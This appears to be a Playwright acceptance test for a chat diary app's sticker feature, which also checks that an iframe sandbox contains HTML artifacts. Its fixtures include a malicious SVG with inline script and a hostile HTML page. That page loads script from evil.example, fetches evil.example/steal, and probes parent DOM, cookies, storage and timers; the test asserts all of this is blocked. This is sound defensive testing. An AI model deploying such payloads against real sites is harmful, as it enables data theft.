// Real Chromium connected diary acceptance:
// 1. Stickers V1 (hand-drawn sticker button, 4-column drawer, multi-file upload, empty-name in-place naming,
//    unnamed sticker ID binding, user multi-bubble vs AI bubble-free ordered segments, duplicate-name random pick,
//    dedicated Sticker Embedding functional model UI & backend isolation)
// 2. HTML Artifact V1.1 (isolated interactive JavaScript preview in opaque-origin sandbox + malicious payload blocking)
// 3. Compact HTML Artifact Header (shrunk single-row header/title/visual pills + >=44px touch targets across 360/390/430/1024px)
import assert from 'node:assert/strict';
import { randomBytes } from 'node:crypto';
import { mkdir, mkdtemp, writeFile, rm } from 'node:fs/promises';
import pg from 'pg';
import { drizzle } from 'drizzle-orm/node-postgres';
import { migrate } from 'drizzle-orm/node-postgres/migrator';
import { chromium } from '@playwright/test';
import { hashPassword } from '../../dist/auth/password.js';
import { createDb } from '../../dist/db/db.js';
import { buildApp } from '../../dist/server/app.js';
import { loadConfig } from '../../dist/config/load.js';
import { InMemorySecretStore, ProviderConnectionSecretService } from '../../dist/secret/index.js';
import {
  UserAccountRepository,
  DeviceSessionRepository,
  ActorRepository,
  AgentProfileRepository,
  ConversationRepository,
  RuntimeConfigRepository,
  ProviderConnectionRepository,
  ProviderModelRepository,
} from '../../dist/repository/index.js';
import { DeviceSessionService } from '../../dist/auth/device-session.js';
import { RuntimeRegistry } from '../../dist/runtime/registry.js';
import { OpenRouterRuntime } from '../../dist/runtime/openrouter/runtime.js';
import { makeConnectedServer } from '../../ui/diary/serve.mjs';

const out = 'reports/yanlan-stickers-html-js-20261119/browser';
await mkdir(out, { recursive: true });

const seed = new URL(process.env.TEST_DATABASE_URL || '');
assert.equal(seed.hostname, '127.0.0.1');
assert.match(seed.pathname, /_test$/);

const admin = new pg.Pool({ connectionString: seed.href });
const dbName = `yanlan_stickers_browser_${randomBytes(4).toString('hex')}_test`;
await admin.query(`CREATE DATABASE ${pg.escapeIdentifier(dbName)} TEMPLATE template0 ENCODING 'UTF8'`);
seed.pathname = `/${dbName}`;
const pool = new pg.Pool({ connectionString: seed.href });
const db = createDb(pool);
const dir = await mkdtemp('/tmp/yanlan-stickers-browser-');

let app;
let server;
let browser;
const checks = [];
const pass = (label, ok, detail = '') => {
  assert.ok(ok, detail ? `${label}: ${detail}` : label);
  checks.push(label);
  console.log(`PASS ${label}`);
};

function makePngBuffer(width = 64, height = 64, r = 120, g = 165, b = 130) {
  // Valid minimal PNG via SVG/Data or 1x1-scaled PNG; here we construct a valid 1x1 PNG with custom RGB or use sharp/zlib
  // Even better: build a real zlib-compressed uncompressed-block PNG of (width x height) so Chromium decodes & renders it!
  const rawRows = [];
  for (let y = 0; y < height; y += 1) {
    const row = Buffer.alloc(1 + width * 4);
    row[0] = 0; // filter type 0
    for (let x = 0; x < width; x += 1) {
      const idx = 1 + x * 4;
      const border = x < 3 || y < 3 || x >= width - 3 || y >= height - 3;
      row[idx] = border ? 75 : r;
      row[idx + 1] = border ? 95 : g;
      row[idx + 2] = border ? 80 : b;
      row[idx + 3] = 255;
    }
    rawRows.push(row);
  }
  const rawData = Buffer.concat(rawRows);
  // Wrap rawData in zlib stored blocks (no compression needed, valid RFC 1950 + 1951)
  const blocks = [Buffer.from([0x78, 0x01])];
  let offset = 0;
  while (offset < rawData.length) {
    const len = Math.min(32768, rawData.length - offset);
    const isLast = offset + len >= rawData.length ? 1 : 0;
    const hdr = Buffer.alloc(5);
    hdr[0] = isLast;
    hdr.writeUInt16LE(len, 1);
    hdr.writeUInt16LE(~len & 0xffff, 3);
    blocks.push(hdr, rawData.subarray(offset, offset + len));
    offset += len;
  }
  // Adler-32 checksum
  let s1 = 1;
  let s2 = 0;
  for (let i = 0; i < rawData.length; i += 1) {
    s1 = (s1 + rawData[i]) % 65521;
    s2 = (s2 + s1) % 65521;
  }
  const adler = Buffer.alloc(4);
  adler.writeUInt32BE(((s2 << 16) | s1) >>> 0, 0);
  blocks.push(adler);
  const idatPayload = Buffer.concat(blocks);

  function crc32(buf) {
    let c = 0xffffffff;
    for (let i = 0; i < buf.length; i += 1) {
      c ^= buf[i];
      for (let k = 0; k < 8; k += 1) {
        c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1;
      }
    }
    return (c ^ 0xffffffff) >>> 0;
  }

  function chunk(type, data) {
    const lenBuf = Buffer.alloc(4);
    lenBuf.writeUInt32BE(data.length, 0);
    const typeAndData = Buffer.concat([Buffer.from(type, 'ascii'), data]);
    const crcBuf = Buffer.alloc(4);
    crcBuf.writeUInt32BE(crc32(typeAndData), 0);
    return Buffer.concat([lenBuf, typeAndData, crcBuf]);
  }

  const ihdr = Buffer.alloc(13);
  ihdr.writeUInt32BE(width, 0);
  ihdr.writeUInt32BE(height, 4);
  ihdr[8] = 8; // bit depth 8
  ihdr[9] = 6; // RGBA
  ihdr[10] = 0;
  ihdr[11] = 0;
  ihdr[12] = 0;

  return Buffer.concat([
    Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    chunk('IHDR', ihdr),
    chunk('IDAT', idatPayload),
    chunk('IEND', Buffer.alloc(0)),
  ]);
}

const HAPPY_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 96 96" width="96" height="96">
  <rect x="6" y="6" width="84" height="84" rx="22" fill="#eef4ec" stroke="#6c7d6e" stroke-width="3"/>
  <circle cx="34" cy="40" r="4.5" fill="#49584c"/>
  <circle cx="62" cy="40" r="4.5" fill="#49584c"/>
  <path d="M32 56 Q48 70 64 56" fill="none" stroke="#49584c" stroke-width="3.5" stroke-linecap="round"/>
</svg>`;

const SIGH_SVG = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 96 96" width="96" height="96">
  <rect x="6" y="6" width="84" height="84" rx="22" fill="#edf1f5" stroke="#6c7885" stroke-width="3"/>
  <path d="M26 38 Q34 44 42 38" fill="none" stroke="#49525c" stroke-width="3" stroke-linecap="round"/>
  <path d="M54 38 Q62 44 70 38" fill="none" stroke="#49525c" stroke-width="3" stroke-linecap="round"/>
  <path d="M36 62 Q48 54 60 62" fill="none" stroke="#49525c" stroke-width="3" stroke-linecap="round"/>
</svg>`;

const MALICIOUS_SVG_STICKER = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 96 96" width="96" height="96" onload="window.__svgStickerPwned=true">
  <script>window.__svgStickerPwned = true;</script>
  <rect x="8" y="8" width="80" height="80" rx="20" fill="#f5efe6" stroke="#857667" stroke-width="3" onclick="window.__svgStickerPwned=true"/>
  <circle cx="34" cy="42" r="4" fill="#5c5146"/>
  <circle cx="62" cy="42" r="4" fill="#5c5146"/>
  <path d="M36 58 H60" stroke="#5c5146" stroke-width="3" stroke-linecap="round"/>
</svg>`;

const INTERACTIVE_JS_HTML = `<!doctype html>
<html lang="zh-CN">
<head>
  <meta charset="utf-8" />
  <title>手绘番茄钟与计数器 — 超长标题窄屏单行省略与紧凑表头验证</title>
  <style>
    body { margin: 0; padding: 14px; background: #f8f9f5; font-family: sans-serif; color: #333a34; }
    .panel { background: #ffffff; border: 1px solid #d4dcd2; border-radius: 12px; padding: 12px; display: grid; gap: 10px; }
    .row { display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
    button { padding: 6px 12px; border: 1px solid #96a89a; border-radius: 8px; background: #e3ece3; color: #2b382e; cursor: pointer; }
    input { padding: 5px 8px; border: 1px solid #c3ccc1; border-radius: 6px; width: 80px; }
    canvas { border: 1px dashed #b7c2b5; border-radius: 6px; background: #fbfcfa; }
  </style>
</head>
<body>
  <div class="panel">
    <div class="row">
      <strong>计数：</strong>
      <span id="counter-val">0</span>
      <button id="inc-btn" type="button">+1</button>
      <span id="timer-status">waiting</span>
    </div>
    <div class="row">
      <input id="calc-in" type="number" value="7" />
      <button id="calc-btn" type="button">平方</button>
      <output id="calc-out">49</output>
    </div>
    <canvas id="art-canvas" width="160" height="44"></canvas>
  </div>
  <script>
    let count = 0;
    const valEl = document.getElementById('counter-val');
    document.getElementById('inc-btn').addEventListener('click', () => {
      count += 1;
      valEl.textContent = String(count);
    });
    document.getElementById('calc-btn').addEventListener('click', () => {
      const n = Number(document.getElementById('calc-in').value || 0);
      document.getElementById('calc-out').textContent = String(n * n);
    });
    const canvas = document.getElementById('art-canvas');
    const ctx = canvas.getContext('2d');
    ctx.fillStyle = '#6f8b74';
    ctx.fillRect(10, 10, 140, 24);
    window.__canvasDrawn = true;
    setTimeout(() => {
      document.getElementById('timer-status').textContent = 'timer-ok';
    }, 30);
  </script>
</body>
</html>`;

const MALICIOUS_JS_HTML = `<!doctype html>
<html>
<head>
  <title>恶意脚本沙箱隔离验证</title>
  <script src="https://evil.example/external.js"></script>
</head>
<body>
  <div id="probe-result">running</div>
  <form id="evil-form" action="https://evil.example/form" method="POST">
    <button id="submit-btn" type="submit">提交</button>
  </form>
  <a id="blocked-link" href="https://evil.example/jump">外链</a>
  <script>
    (async function runProbes() {
      const report = {
        origin: window.origin,
        frameElementIsNull: window.frameElement === null,
        parentDomBlocked: false,
        topDomBlocked: false,
        parentWriteBlocked: false,
        openResult: window.open('https://evil.example/popup'),
        cookieBlocked: false,
        storageBlocked: false,
        apiFetchBlocked: false,
        extFetchBlocked: false,
        timerCapEnforced: false
      };
      try {
        void window.parent.document;
      } catch (_) {
        report.parentDomBlocked = true;
      }
      try {
        void window.top.document;
      } catch (_) {
        report.topDomBlocked = true;
      }
      try {
        window.parent.__pwned = 'from-iframe';
      } catch (_) {
        report.parentWriteBlocked = true;
      }
      try {
        const c = document.cookie;
        document.cookie = 'pwn=1';
        report.cookieBlocked = !c;
      } catch (_) {
        report.cookieBlocked = true;
      }
      try {
        window.localStorage.getItem('x');
      } catch (_) {
        report.storageBlocked = true;
      }
      try {
        await fetch('/api/v1/conversations');
      } catch (_) {
        report.apiFetchBlocked = true;
      }
      try {
        await fetch('https://evil.example/steal');
      } catch (_) {
        report.extFetchBlocked = true;
      }
      let spawned = 0;
      const ids = [];
      for (let i = 0; i < 300; i++) {
        const id = setInterval(() => {}, 10);
        if (id > 0) {
          spawned++;
          ids.push(id);
        }
      }
      ids.forEach(clearInterval);
      report.timerCapEnforced = spawned > 0 && spawned <= 128;
      window.__securityProbe = report;
      document.getElementById('probe-result').textContent = JSON.stringify(report);
    })();
  </script>
</body>
</html>`;

try {
  await migrate(drizzle(pool), { migrationsFolder: 'drizzle' });

  const fileHappyPng = `${dir}/happy1.png`;
  const fileHappySvg = `${dir}/happy2.svg`;
  const fileSighSvg = `${dir}/sigh.svg`;
  const fileMaliciousSvg = `${dir}/malicious.svg`;
  await writeFile(fileHappyPng, makePngBuffer(72, 72, 134, 176, 142));
  await writeFile(fileHappySvg, HAPPY_SVG, 'utf8');
  await writeFile(fileSighSvg, SIGH_SVG, 'utf8');
  await writeFile(fileMaliciousSvg, MALICIOUS_SVG_STICKER, 'utf8');

  const secret = new InMemorySecretStore(randomBytes(32).toString('base64'));
  const password = randomBytes(12).toString('base64url');
  const user = await new UserAccountRepository(db).create({
    username: 'fictional-stickers-browser',
    passwordHash: await hashPassword(password),
  });
  const session = await new DeviceSessionService(new DeviceSessionRepository(db)).issue(user.id, {});
  const agent = await new ActorRepository(db).create({
    slug: 'fictional-sticker-companion',
    name: '林间小鹿',
  });
  const cid = (
    await new ConversationRepository(db).create({
      agentId: agent.id,
      title: '手绘表情包与可交互 HTML 作品验收',
    })
  ).id;

  await new AgentProfileRepository(db).upsert({
    agentId: agent.id,
    systemPrompt: '你是一位温柔的伙伴。',
    userManaged: { configuration_state: 'ready' },
  });

  const connection = await new ProviderConnectionSecretService(new ProviderConnectionRepository(db), secret).create({
    provider: 'openai-compatible',
    baseUrl: 'https://fixture.example/v1',
    name: '虚构通用连接',
    apiKey: 'fictional-only',
  });
  await new ProviderModelRepository(db).upsertMany(
    connection.id,
    [{ modelId: 'fictional-chat-v1', contextLength: 32768 }],
    new Date(),
  );
  await new RuntimeConfigRepository(db).create({
    agentId: agent.id,
    runtimeType: 'openai-compatible',
    providerConnectionId: connection.id,
    model: 'fictional-chat-v1',
    params: { context_window_tokens: 32768 },
    capabilities: { input_modalities: ['text'], tools: false },
  });

  let turnCount = 0;
  const registry = new RuntimeRegistry().register('openai-compatible', () =>
    new OpenRouterRuntime({
      apiKey: 'fictional-only',
      runtimeIdentity: 'openai-compatible',
      baseUrl: 'https://fixture.example/v1',
      fetchImpl: async () => {
        turnCount += 1;
        const replyContent =
          turnCount === 1
            ? [
                '收到你的表情啦！先给你一个笑脸：<表情：开心>然后再附上一段可交互 HTML 作品和未匹配的字面量<表情：不存在的表情>：',
                '',
                '```html',
                INTERACTIVE_JS_HTML,
                '```',
                '',
                '```html',
                MALICIOUS_JS_HTML,
                '```',
              ].join('\n')
            : '第二轮回复<表情：猫猫叹气>一切安好。';
        return new Response(
          `data: ${JSON.stringify({ choices: [{ delta: { content: replyContent }, finish_reason: 'stop' }] })}\n\ndata: [DONE]\n\n`,
          { headers: { 'content-type': 'text/event-stream' } },
        );
      },
    }),
  );

  let embeddingRequests = 0;
  app = buildApp({
    db,
    logger: false,
    secretStore: secret,
    runtimeRegistry: registry,
    stickerEmbeddingFetch: async () => {
      embeddingRequests += 1;
      return Response.json({
        data: [{ index: 0, embedding: [0.6, 0.4, 0.5, 0.5] }],
        usage: { prompt_tokens: 5, total_tokens: 5 },
      });
    },
    config: loadConfig({
      NODE_ENV: 'test',
      LOG_LEVEL: 'silent',
      YANLAN_ATTACHMENT_DIR: `${dir}/attachments`,
      AVATAR_DATA_DIR: `${dir}/avatars`,
    }),
  });

  await app.listen({ host: '127.0.0.1', port: 0 });
  server = makeConnectedServer({ backendPort: app.server.address().port });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const base = `http://127.0.0.1:${server.address().port}`;

  browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
  const context = await browser.newContext({
    viewport: { width: 390, height: 844 },
    hasTouch: true,
  });
  await context.addCookies([
    {
      name: 'yanlan_session',
      value: session.token,
      url: base,
      httpOnly: true,
      sameSite: 'Strict',
    },
  ]);

  const page = await context.newPage();
  const pageErrors = [];
  const externalBlockedRequests = [];
  page.on('pageerror', (err) => pageErrors.push(err.message));
  page.on('request', (req) => {
    if (req.url().includes('evil.example')) {
      externalBlockedRequests.push(req.url());
    }
  });

  const mainResp = await page.goto(base);
  const parentCsp = mainResp.headers()['content-security-policy'] || '';
  pass(
    'Parent PWA retains strict script-src self CSP',
    parentCsp.includes("script-src 'self'") && !parentCsp.includes("script-src 'unsafe-inline'"),
  );

  await page.locator('#yl-splash').waitFor({ state: 'detached' });
  await page.evaluate(
    (e) => window.YanlanDiaryLive.nativeOpenNotification(e),
    { conversation_id: cid, agent_id: agent.id },
  );
  await page.locator('.sticker-toggle').waitFor();

  // 1. Verify sticker button position & touch target
  const toolbarGeom = await page.evaluate(() => {
    const sticker = document.querySelector('.sticker-toggle')?.getBoundingClientRect();
    const mic = document.querySelector('.voice-mic')?.getBoundingClientRect();
    const send = document.querySelector('.composer-tools .send')?.getBoundingClientRect();
    return {
      stickerWidth: sticker?.width ?? 0,
      stickerHeight: sticker?.height ?? 0,
      stickerRight: sticker?.right ?? 0,
      micLeft: mic?.left ?? 0,
      micRight: mic?.right ?? 0,
      sendLeft: send?.left ?? 0,
    };
  });
  pass(
    'Sticker button is >=44x44px and positioned to the left of voice-mic',
    toolbarGeom.stickerWidth >= 44 &&
      toolbarGeom.stickerHeight >= 44 &&
      toolbarGeom.stickerRight <= toolbarGeom.micLeft + 1 &&
      toolbarGeom.micRight <= toolbarGeom.sendLeft + 1,
  );

  // 2. Open sticker drawer & verify 4-column grid + cell 0 dashed '+' upload
  await page.locator('.sticker-toggle').click();
  await page.locator('#yanlan-sticker-drawer:not([hidden])').waitFor();
  const drawerLayout = await page.evaluate(() => {
    const drawer = document.getElementById('yanlan-sticker-drawer');
    const grid = drawer.querySelector('.sticker-grid');
    const cols = getComputedStyle(grid).gridTemplateColumns.trim().split(/\s+/).length;
    const firstCell = grid.firstElementChild;
    const textarea = document.querySelector('.composer textarea[name="message"]');
    const topbar = document.querySelector('.topbar');
    return {
      cols,
      firstIsAddCell: firstCell?.classList.contains('sticker-add-cell') ?? false,
      multipleSupported: firstCell?.querySelector('input[type="file"]')?.multiple ?? false,
      textareaVisible: textarea.getBoundingClientRect().height > 20,
      topbarVisible: topbar.getBoundingClientRect().top >= 0,
    };
  });
  pass(
    'Sticker drawer opens with 4-column grid, cell 0 multi-file upload, keeping topbar and textarea visible',
    drawerLayout.cols === 4 &&
      drawerLayout.firstIsAddCell &&
      drawerLayout.multipleSupported &&
      drawerLayout.textareaVisible &&
      drawerLayout.topbarVisible,
  );

  // 3. Batch multi-file upload (PNG, safe SVG, sigh SVG, malicious SVG)
  await page
    .locator('.sticker-file-input')
    .setInputFiles([fileHappyPng, fileHappySvg, fileSighSvg, fileMaliciousSvg]);
  await page.waitForFunction(() => document.querySelectorAll('.sticker-cell:not(.sticker-add-cell)').length === 4);

  const defaultUnnamed = await page.evaluate(() => {
    const btns = [...document.querySelectorAll('.sticker-name-btn')];
    return {
      count: btns.length,
      allUnnamedPlaceholder: btns.every((b) => b.classList.contains('is-unnamed') && b.textContent.trim() === '点击命名'),
      svgPwned: Boolean(window.__svgStickerPwned),
    };
  });
  pass(
    'Multi-file uploaded stickers default to empty name ("点击命名") and malicious SVG script never executes',
    defaultUnnamed.count === 4 && defaultUnnamed.allUnnamedPlaceholder && !defaultUnnamed.svgPwned,
  );

  // 4. In-place naming: name cell 1 "开心", cell 2 "开心" (duplicate name), cell 3 "猫猫叹气", leave cell 4 unnamed
  const nameStickers = ['开心', '开心', '猫猫叹气'];
  for (let i = 0; i < nameStickers.length; i += 1) {
    const cell = page.locator('.sticker-cell:not(.sticker-add-cell)').nth(i);
    await cell.locator('.sticker-name-btn').click();
    const input = cell.locator('.sticker-name-input');
    await input.waitFor();
    await input.fill(nameStickers[i]);
    await input.press('Enter');
    await cell.locator('.sticker-name-btn', { hasText: nameStickers[i] }).waitFor();
  }
  pass(
    'In-place naming below sticker image saves on Enter while keeping 4th sticker unnamed',
    (await page.locator('.sticker-name-btn.is-unnamed').count()) === 1,
  );

  await page.evaluate(() => window.YanlanStatus?.dismiss());
  await page.screenshot({ path: `${out}/sticker-drawer-390.png` });

  // 5. Compose user message: type "123", click "开心" sticker, type "456", click unnamed sticker ("<表情：表情>")
  const ta = page.locator('.composer textarea[name="message"]');
  await ta.fill('123');
  await page.locator('.sticker-cell:not(.sticker-add-cell)').nth(0).locator('.sticker-pick').click();
  const afterFirstClick = await ta.inputValue();
  pass('Clicking named sticker inserts <表情：开心> at cursor', afterFirstClick === '123<表情：开心>');

  await ta.focus();
  await page.keyboard.type('456');
  // Click unnamed 4th sticker -> inserts <表情：表情> bound to its exact sticker_id
  const unnamedId = await page.locator('.sticker-cell:not(.sticker-add-cell)').nth(3).getAttribute('data-sticker-id');
  await page.locator('.sticker-cell:not(.sticker-add-cell)').nth(3).locator('.sticker-pick').click();
  const fullDraft = await ta.inputValue();
  pass('Clicking unnamed sticker inserts <表情：表情> at cursor', fullDraft === '123<表情：开心>456<表情：表情>');

  // Close drawer and send message
  await page.locator('.sticker-toggle').click();
  await page.locator('.composer button.send').click();

  // Wait for assistant reply to finish
  await page.waitForFunction(
    (cId) => !window.YanlanDiaryLive.flowRunning(cId),
    cid,
  );
  await page.waitForTimeout(300);

  // 6. Verify user message ordered multi-segment rendering (bubbles for text, no bubble for stickers, single article/avatar/timestamp)
  const userMsgCheck = await page.evaluate((expectedUnnamedId) => {
    const userArticles = [...document.querySelectorAll('article.message.user')];
    const art = userArticles[0];
    if (!art) return null;
    const body = art.querySelector(':scope > .message-text');
    const children = [...(body?.children || [])];
    const kinds = children.map((c) => ({
      cls: c.className,
      kind: c.dataset.segmentKind,
      text: c.textContent?.trim() || '',
      stickerId: c.dataset.stickerId || '',
      bg: getComputedStyle(c).backgroundColor,
      top: c.getBoundingClientRect().top,
      bottom: c.getBoundingClientRect().bottom,
      imgLoaded:
        c.dataset.segmentKind === 'sticker'
          ? Boolean(c.querySelector('img')?.complete && c.querySelector('img')?.naturalWidth > 0)
          : true,
    }));
    return {
      articleCount: userArticles.length,
      avatarCount: art.querySelectorAll('.user-avatar').length,
      metaCount: art.querySelectorAll('.user-message-meta').length,
      bodyBg: getComputedStyle(body).backgroundColor,
      kinds,
      unnamedMatchedExactId: kinds[3]?.stickerId === expectedUnnamedId,
    };
  }, unnamedId);

  pass(
    'User message renders as 1 article with 1 avatar/timestamp and ordered [text("123"), sticker("开心"), text("456"), sticker(unnamed)] segments',
    userMsgCheck &&
      userMsgCheck.articleCount === 1 &&
      userMsgCheck.avatarCount === 1 &&
      userMsgCheck.metaCount === 1 &&
      userMsgCheck.bodyBg === 'rgba(0, 0, 0, 0)' &&
      userMsgCheck.kinds.length === 4 &&
      userMsgCheck.kinds[0].kind === 'text' &&
      userMsgCheck.kinds[0].text === '123' &&
      userMsgCheck.kinds[0].bg !== 'rgba(0, 0, 0, 0)' &&
      userMsgCheck.kinds[1].kind === 'sticker' &&
      userMsgCheck.kinds[1].bg === 'rgba(0, 0, 0, 0)' &&
      userMsgCheck.kinds[1].imgLoaded &&
      userMsgCheck.kinds[1].top >= userMsgCheck.kinds[0].bottom - 2 &&
      userMsgCheck.kinds[2].kind === 'text' &&
      userMsgCheck.kinds[2].text === '456' &&
      userMsgCheck.kinds[2].bg !== 'rgba(0, 0, 0, 0)' &&
      userMsgCheck.kinds[2].top >= userMsgCheck.kinds[1].bottom - 2 &&
      userMsgCheck.kinds[3].kind === 'sticker' &&
      userMsgCheck.kinds[3].bg === 'rgba(0, 0, 0, 0)' &&
      userMsgCheck.kinds[3].imgLoaded &&
      userMsgCheck.unnamedMatchedExactId,
    JSON.stringify(userMsgCheck),
  );

  // 7. Verify assistant message ordered multi-segment rendering (no bubble on text, no bubble on sticker, unmatched token preserved, HTML Artifact cards rendered)
  const aiMsgCheck = await page.evaluate(() => {
    const art = document.querySelector('article.message.assistant');
    if (!art) return null;
    const body = art.querySelector(':scope > .message-text');
    const children = [...(body?.children || [])];
    return {
      segmentCount: children.length,
      seg0Kind: children[0]?.dataset.segmentKind,
      seg0Bg: children[0] ? getComputedStyle(children[0]).backgroundColor : '',
      seg0Text: children[0]?.textContent || '',
      seg1Kind: children[1]?.dataset.segmentKind,
      seg1Bg: children[1] ? getComputedStyle(children[1]).backgroundColor : '',
      seg1ImgLoaded: Boolean(
        children[1]?.querySelector('img')?.complete && children[1]?.querySelector('img')?.naturalWidth > 0,
      ),
      seg2Kind: children[2]?.dataset.segmentKind,
      seg2Bg: children[2] ? getComputedStyle(children[2]).backgroundColor : '',
      seg2HasUnmatchedLiteral: (children[2]?.textContent || '').includes('<表情：不存在的表情>'),
      seg2ArtifactCount: children[2]?.querySelectorAll('.code-block.html-artifact').length ?? 0,
    };
  });
  pass(
    'Assistant message renders bubble-free text segments, standalone bubble-free sticker row, literal unmatched token, and HTML Artifact cards',
    aiMsgCheck &&
      aiMsgCheck.segmentCount === 3 &&
      aiMsgCheck.seg0Kind === 'text' &&
      aiMsgCheck.seg0Bg === 'rgba(0, 0, 0, 0)' &&
      aiMsgCheck.seg1Kind === 'sticker' &&
      aiMsgCheck.seg1Bg === 'rgba(0, 0, 0, 0)' &&
      aiMsgCheck.seg1ImgLoaded &&
      aiMsgCheck.seg2Kind === 'text' &&
      aiMsgCheck.seg2Bg === 'rgba(0, 0, 0, 0)' &&
      aiMsgCheck.seg2HasUnmatchedLiteral &&
      aiMsgCheck.seg2ArtifactCount === 2,
    JSON.stringify(aiMsgCheck),
  );

  // 8. Verify HTML Artifact V1.1 interactive JS execution inside isolated sandbox iframe
  const firstFrameHandle = await page.locator('.code-block.html-artifact').first().locator('iframe.html-artifact-frame').elementHandle();
  const firstFrame = await firstFrameHandle.contentFrame();
  await firstFrame.locator('#counter-val').waitFor();
  await firstFrame.waitForFunction(() => document.getElementById('timer-status')?.textContent === 'timer-ok');

  await firstFrame.locator('#inc-btn').click();
  await firstFrame.locator('#inc-btn').click();
  await firstFrame.locator('#calc-in').fill('12');
  await firstFrame.locator('#calc-btn').click();

  const jsInteractiveState = await firstFrame.evaluate(() => ({
    counter: document.getElementById('counter-val')?.textContent,
    calcOut: document.getElementById('calc-out')?.textContent,
    timerStatus: document.getElementById('timer-status')?.textContent,
    canvasDrawn: Boolean(window.__canvasDrawn),
    origin: window.origin,
  }));
  pass(
    'HTML Artifact V1.1 executes inline JS (click counter, calculator input, Canvas 2D, setTimeout) inside opaque null origin',
    jsInteractiveState.counter === '2' &&
      jsInteractiveState.calcOut === '144' &&
      jsInteractiveState.timerStatus === 'timer-ok' &&
      jsInteractiveState.canvasDrawn === true &&
      jsInteractiveState.origin === 'null',
  );

  // Switch between 预览 and 代码 and back to 预览 -> live JS counter state ("2") is preserved!
  const firstCard = page.locator('.code-block.html-artifact').first();
  await firstCard.locator('.html-artifact-tab[data-artifact-mode="code"]').click();
  pass('Switching to 代码 hides preview pane and shows code pane', await firstCard.locator('.html-artifact-code').isVisible());
  await firstCard.locator('.html-artifact-tab[data-artifact-mode="preview"]').click();
  const counterAfterSwitch = await firstFrame.locator('#counter-val').textContent();
  pass('Switching back to 预览 preserves live DOM/JS state inside sandboxed iframe', counterAfterSwitch === '2');

  // 9. Verify HTML Artifact V1.1 malicious JS isolation (parent DOM, cookie, storage, /api/v1/*, external network, window.open, timer bomb)
  const secondFrameHandle = await page.locator('.code-block.html-artifact').nth(1).locator('iframe.html-artifact-frame').elementHandle();
  const secondFrame = await secondFrameHandle.contentFrame();
  await secondFrame.waitForFunction(() => Boolean(window.__securityProbe));
  const securityProbe = await secondFrame.evaluate(() => window.__securityProbe);
  const parentUntouched = await page.evaluate(() => ({
    pwned: window.__pwned,
    svgPwned: window.__svgStickerPwned,
  }));
  pass(
    'HTML Artifact V1.1 blocks parent/top DOM, frameElement, window.open, cookie, localStorage, API fetch, external fetch, and timer bomb',
    securityProbe.origin === 'null' &&
      securityProbe.parentDomBlocked === true &&
      securityProbe.topDomBlocked === true &&
      securityProbe.parentWriteBlocked === true &&
      securityProbe.frameElementIsNull === true &&
      securityProbe.openResult === null &&
      securityProbe.cookieBlocked === true &&
      securityProbe.storageBlocked === true &&
      securityProbe.apiFetchBlocked === true &&
      securityProbe.extFetchBlocked === true &&
      securityProbe.timerCapEnforced === true &&
      parentUntouched.pwned === undefined &&
      parentUntouched.svgPwned === undefined &&
      externalBlockedRequests.length === 0,
    JSON.stringify({ securityProbe, parentUntouched, externalBlockedRequests }),
  );

  // 10. Verify Compact HTML Artifact Header geometry across 360px, 390px, 430px, 1024px, and 390x480 keyboard viewport
  const headerMetricsByViewport = {};
  for (const vp of [
    { width: 360, height: 800, label: '360' },
    { width: 390, height: 844, label: '390' },
    { width: 430, height: 932, label: '430' },
    { width: 1024, height: 768, label: '1024' },
    { width: 390, height: 480, label: '390x480' },
  ]) {
    await page.setViewportSize({ width: vp.width, height: vp.height });
    const m = await firstCard.evaluate((card) => {
      const head = card.querySelector('.html-artifact-head');
      const title = card.querySelector('.html-artifact-title');
      const name = card.querySelector('.html-artifact-name');
      const svg = title.querySelector('svg');
      const btns = [...card.querySelectorAll('.html-artifact-tab, .html-artifact-btn')];
      const headRect = head.getBoundingClientRect();
      const titleRect = title.getBoundingClientRect();
      const btnRects = btns.map((b) => b.getBoundingClientRect());
      let noOverlap = true;
      for (let i = 0; i < btnRects.length - 1; i += 1) {
        if (btnRects[i].right > btnRects[i + 1].left + 0.5) noOverlap = false;
      }
      const sameRow =
        Math.abs((titleRect.top + titleRect.bottom) / 2 - (btnRects[0].top + btnRects[0].bottom) / 2) < 10;
      return {
        headHeight: Math.round(headRect.height * 10) / 10,
        titleFontSize: getComputedStyle(title).fontSize,
        iconWidth: Math.round(svg.getBoundingClientRect().width),
        nameEllipsis: getComputedStyle(name).textOverflow === 'ellipsis' && getComputedStyle(name).whiteSpace === 'nowrap',
        btnFontSize: getComputedStyle(btns[0]).fontSize,
        minBtnWidth: Math.min(...btnRects.map((r) => Math.round(r.width))),
        minBtnHeight: Math.min(...btnRects.map((r) => Math.round(r.height))),
        noOverlap,
        sameRow,
        noHorizontalOverflow: document.documentElement.scrollWidth <= window.innerWidth,
      };
    });
    headerMetricsByViewport[vp.label] = m;
    pass(
      `Compact HTML Artifact header at ${vp.label} stays single-row (<=42px tall, actual ${m.headHeight}px) with >=44px non-overlapping touch targets`,
      m.headHeight <= 42 &&
        m.titleFontSize === '12px' &&
        m.iconWidth === 13 &&
        m.nameEllipsis &&
        m.minBtnWidth >= 44 &&
        m.minBtnHeight >= 44 &&
        m.noOverlap &&
        m.sameRow &&
        m.noHorizontalOverflow,
    );
    await page.screenshot({ path: `${out}/chat-stickers-artifact-${vp.label}.png` });
  }

  await page.setViewportSize({ width: 390, height: 844 });
  await firstCard.screenshot({ path: `${out}/html-artifact-compact-card-390.png` });
  await page.locator('article.message.user').first().screenshot({ path: `${out}/user-sticker-segments-390.png` });

  // 11. Test deleting a sticker from drawer -> historical message still renders its sticker image!
  await page.locator('.sticker-toggle').click();
  await page.locator('#yanlan-sticker-drawer:not([hidden])').waitFor();
  const beforeDelCount = await page.locator('.sticker-cell:not(.sticker-add-cell)').count();
  await page.locator('.sticker-cell:not(.sticker-add-cell)').nth(3).locator('.sticker-delete').click();
  await page.waitForFunction(
    (expected) => document.querySelectorAll('.sticker-cell:not(.sticker-add-cell)').length === expected,
    beforeDelCount - 1,
  );
  await page.reload();
  await page.locator('#yl-splash').waitFor({ state: 'detached' });
  await page.evaluate(
    (e) => window.YanlanDiaryLive.nativeOpenNotification(e),
    { conversation_id: cid, agent_id: agent.id },
  );
